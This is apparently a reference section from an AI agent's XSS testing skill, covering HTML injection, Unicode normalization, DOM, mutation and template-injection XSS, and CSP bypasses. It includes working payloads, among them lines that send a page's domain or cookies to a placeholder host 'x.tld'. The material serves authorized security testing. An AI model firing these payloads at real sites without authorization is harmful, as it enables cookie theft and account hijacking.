# xss: key vulnerabilities

Reference material for the `xss` skill, moved out of SKILL.md unchanged.

## Key Vulnerabilities (continued)
### Scriptless HTML Injection

Do not require JavaScript execution before you report HTML injection. Prove that the browser creates attacker-controlled markup and a concrete security effect.

Test base or form target changes, external requests, deceptive content, DOM clobbering through `id` or `name`, and dangling markup. Report XSS only when you prove a script-capable execution path. Do not dismiss HTML injection only because CSP blocks scripts.

### Unicode Normalization

Test normalization only when the target performs it. NFKC can fold fullwidth delimiters such as `＜` and `＞` into HTML syntax.

Map validation, normalization, sanitization, encoding, and parsing in order. Start with the harmless canary `＜h1 id="baz-nfkc"＞marker＜/h1＞`.

Report a bypass only when normalization creates dangerous syntax that reaches an unprotected sink. Load `semantic_confusion` when components interpret the value differently.

### Second-Order Rendering

Follow stored values into previews, administrative pages, email, exports, and hydration. Record which stage transforms and parses the value.

### DOM XSS

**Sources**
- `location.*` (hash/search), `document.referrer`, postMessage, storage, service worker messages

**Sinks**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`
- `setAttribute`, `setTimeout`/`setInterval` with strings
- `eval`/`Function`, `new Worker` with blob URLs

**Vulnerable Pattern**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

### Mutation XSS

Leverage parser repairs to morph safe-looking markup into executable code (e.g., noscript, malformed tags):
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

### Template Injection

Server or client templates evaluating expressions (AngularJS legacy, Handlebars helpers, lodash templates):
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

### CSP Bypass

(Full policy-evaluation walkthrough and gadget catalog: `csp_bypass`; scriptless alternatives: `css_injection`, `dangling_markup`.)

- Weak policies: missing nonces/hashes, wildcards, `data:` `blob:` allowed, inline events allowed
- Script gadgets: JSONP endpoints, libraries exposing function constructors
- Import maps or modulepreload lax policies
- Base tag injection to retarget relative script URLs
- Dynamic module import with allowed origins

### Trusted Types Bypass

- Custom policies returning unsanitized strings; abuse policy whitelists
- Sinks not covered by Trusted Types (CSS, URL handlers) and pivot via gadgets
